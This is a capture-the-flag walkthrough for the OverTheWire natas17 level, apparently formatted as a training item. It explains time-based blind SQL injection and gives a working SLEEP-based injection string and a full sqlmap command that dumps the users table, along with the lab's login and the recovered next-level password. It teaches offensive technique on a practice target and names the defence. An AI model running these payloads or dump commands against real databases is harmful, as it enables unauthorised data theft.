INSTRUCTION:

http://natas17.natas.labs.overthewire.org
username: natas17   password: 8Ps3H0GWbn5rd9S7GmAdgQNdkhPkq9cw
Same "find out if a user exists" box as natas15, "View sourcecode" available. Goal: natas18 password.

SOLUTION:

source is just like natas15 BUT every print/echo is commented out. so the page gives me NOTHING back, not even "user exists" / "doesn't exist". the boolean oracle from natas15 is gone. when you have zero output difference, you fall back to a TIME oracle: make the database sleep when your condition is true, and measure how long the response takes.

injection (for the natas18 password, char by char):
  username = natas18" AND IF(password LIKE BINARY "a%", SLEEP(3), 0) -- -
- if the password starts with "a", the query runs SLEEP(3) -> response is ~3s slow.
- if not, it returns instantly.
so "slow response" == "this guess is correct". loop over the charset and positions, same as before but timing instead of reading text.

i let sqlmap do the time-based extraction:
  ./sqlmap.py --auth-cred="natas17:8Ps3H0GWbn5rd9S7GmAdgQNdkhPkq9cw" --auth-type=BASIC \
    -u 'http://natas17.natas.labs.overthewire.org/index.php' --data "username=natas17" \
    --level 3 --dbms=mysql -p username -D natas17 -T users --dump --batch

it recovers:
natas18 : xvKIqDjy4OPv7wCRgDlmj0pFsCsDjhdP

password for natas18:
xvKIqDjy4OPv7wCRgDlmj0pFsCsDjhdP

KNOWLEDGE:

time-based blind SQLi is the last resort when the app leaks NO observable difference in its output. you smuggle in a conditional delay (MySQL SLEEP(), IF(cond,SLEEP(n),0), or BENCHMARK()) and use the RESPONSE TIME as your single bit: slow = true, fast = false. it's the slowest extraction method (you wait n seconds per true bit) and noisy against network jitter, but it works on totally "blind" endpoints. same defence as all SQLi: parameterised queries.
